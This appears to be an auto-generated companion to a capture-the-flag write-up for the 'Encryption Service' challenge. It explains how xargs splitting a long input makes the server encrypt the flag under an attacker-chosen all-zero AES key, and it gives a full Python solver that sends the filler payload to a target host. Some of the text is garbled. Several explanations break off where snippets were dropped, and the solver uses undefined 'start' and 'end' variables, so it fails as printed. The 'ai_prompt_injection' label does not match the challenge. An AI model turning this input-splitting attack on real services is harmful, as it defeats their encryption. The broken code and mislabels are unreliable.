# Encryption Service — Write-up (258 solves)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-80A8B9FE4D830D5E`
> Repository: quocbao210/UofTCTF-2026-WriteUp
> Original path: UofTCTF/Misc/Encryption Service/WRITEUP.md
> Source: https://github.com/quocbao210/UofTCTF-2026-WriteUp/blob/2fa6a29f1e60a85bdb174d9b7f10e5648166675d/UofTCTF/Misc/Encryption%20Service/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** UofTCTF
**Difficulty:** 

## Description

The service promises “free encrypted flags”, but never gives you the AES key. Normally, if the flag is encrypted with AES-CBC using a random secret key, you *cannot* decrypt it without that key. So the “intended” obstacle is: You can get Enc(flag) as many times as you want But the key is unknown and changes each connection So “real crypto” decryption should be impossible The twist is that the service doesn’t just have crypto — it has a command-line / scripting bug that lets us make the server encrypt the flag under a key we choose.

## Concept

xargs reads text from stdin and turns it into command-line arguments. Key details: It splits input on whitespace (spaces/newlines/tabs) It tries to build one long command If the command would exceed the system’s maximum command-line length, xargs automatically runs the command multiple times So instead of: it can become:

## Objective

Reproduce the documented solution for Encryption Service — Write-up (258 solves) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- run.sh
- What `xargs` does (important beginner concept)
- What `xargs` does (important beginner concept) (command 2)
- Why that breaks the encryption scheme

## Tools

python, pycryptodome

## Phases

### analysis: `run.sh`

This is the actual “service” logic: 1. Generates a random key (16 bytes) and writes it as hex to /tmp/input.txt (first line) 2. Reads your lines until you send EOF, appending each line to /tmp/input.txt 3. Appends the real flag from /flag.txt to /tmp/input.txt 4. Encrypts everything with: This one line is the vulnerability.

```bash
cat "$OUTFILE" | xargs /app/enc.py
```

### analysis: What `xargs` does (important beginner concept)

xargs reads text from stdin and turns it into command-line arguments. Key details: It splits input on whitespace (spaces/newlines/tabs) It tries to build one long command If the command would exceed the system’s maximum command-line length, xargs automatically runs the command multiple times So instead of: it can become:

```bash
/app/enc.py
```

### analysis: What `xargs` does (important beginner concept) (command 2)

xargs reads text from stdin and turns it into command-line arguments. Key details: It splits input on whitespace (spaces/newlines/tabs) It tries to build one long command If the command would exceed the system’s maximum command-line length, xargs automatically runs the command multiple times So instead of: it can become:

```bash
/app/enc.py  
/app/enc.py 
/app/enc.py 
...
```

### analysis: Why that breaks the encryption scheme

enc.py interprets its first argument as the AES key: So if xargs runs enc.py multiple times, then each new invocation uses a different “first argument” as the key. That means: First invocation: key = the real random key (good for them) A later invocation: key = *whatever token happens to be first in that invocation* (potentially attacker-controlled) If we can make a later invocation start at a token that we control and that is a valid 32-hex-character key, we win.

```py
key_hex = sys.argv[1]
```

### flag_recovery: 4) Exploit idea (how we force “encrypt flag with our key”)

Goal: make xargs start a new enc.py process at a token we choose: We will include a line that is exactly a valid AES key in hex (32 hex chars), e.g.: <REDACTED_HASH> We will send a huge amount of filler before it (lots of As) so xargs is forced to split into multiple commands If the split happens right before our key token, then one enc.py invocation becomes: Now the service has encrypted the flag using our known key. We can decrypt locally.

```bash
/app/enc.py 00000000000000000000000000000000
```

### analysis: What to expect from the server output

Each enc.py invocation prints one hex string: So when xargs runs enc.py multiple times, you’ll receive multiple hex lines. We just try to decrypt each line with our chosen key; only the one that used our key will decrypt cleanly and contain uoftctf{...}.

Documented artifact:

### analysis: Step 1 — Pick a key you know

Use all-zero key (16 bytes):

**Expected:** 00000000000000000000000000000000

### exploitation: 6) Solver script (Python)

Save as solve.py locally (or just run it in a Python environment with pycryptodome installed): Run:

```py
import re
import socket
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

HOST = "{target_ip}"
PORT = 5000

KNOWN_KEY_HEX = "00" * 16
KNOWN_KEY = bytes.fromhex(KNOWN_KEY_HEX)

def main():
    # Build payload: lots of filler, then our chosen 32-hex key, then EOF
    lines = ["A" * 1000] * 130
    lines.append("A" * 864)
    lines.append(KNOWN_KEY_HEX)
    lines.append("EOF")
    payload = "\n".join(lines) + "\n"

    # Connect + send
    s = socket.create_connection((HOST, PORT))
    s.sendall(payload.encode())

    # Read all output
    data = b""
    while True:
        chunk = s.recv(65536)
        if not chunk:
            break
        data += chunk
    s.close()

    text = data.decode(errors="replace")

    # Collect hex-only lines (each is one enc.py output)
    hex_lines = []
    for line in text.splitlines():
        line = line.strip()
        if re.fullmatch(r"[0-9a-fA-F]+", line) and len(line) >= 64 and len(line) % 32 == 0:
            hex_lines.append(line)

    # Try decrypting each ciphertext with our known key
    for h in hex_lines:
        blob = bytes.fromhex(h)
        iv, ct = blob[:16], blob[16:]

        pt = AES.new(KNOWN_KEY, AES.MODE_CBC, iv).decrypt(ct)
        try:
            pt = unpad(pt, 16)
        except ValueError:
            continue

        try:
            spt = pt.decode()
        except UnicodeDecodeError:
            continue

        if "<REDACTED_FLAG>" in spt:
            # Print just the flag-looking part
            start = spt.index("<REDACTED_FLAG>", start) + 1
            print(spt[start:end])
            return

    print("Did not find flag; try increasing filler size and retry.")

if __name__ == "__main__":
    main()
```

### exploitation: 6) Solver script (Python) (command 2)

Save as solve.py locally (or just run it in a Python environment with pycryptodome installed): Run:

```bash
python3 solve.py
```

## Source

- Repository: `quocbao210/UofTCTF-2026-WriteUp`
- Path: `UofTCTF/Misc/Encryption Service/WRITEUP.md`
- Commit: `2fa6a29f1e60a85bdb174d9b7f10e5648166675d`
- URL: https://github.com/quocbao210/UofTCTF-2026-WriteUp/blob/2fa6a29f1e60a85bdb174d9b7f10e5648166675d/UofTCTF/Misc/Encryption%20Service/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
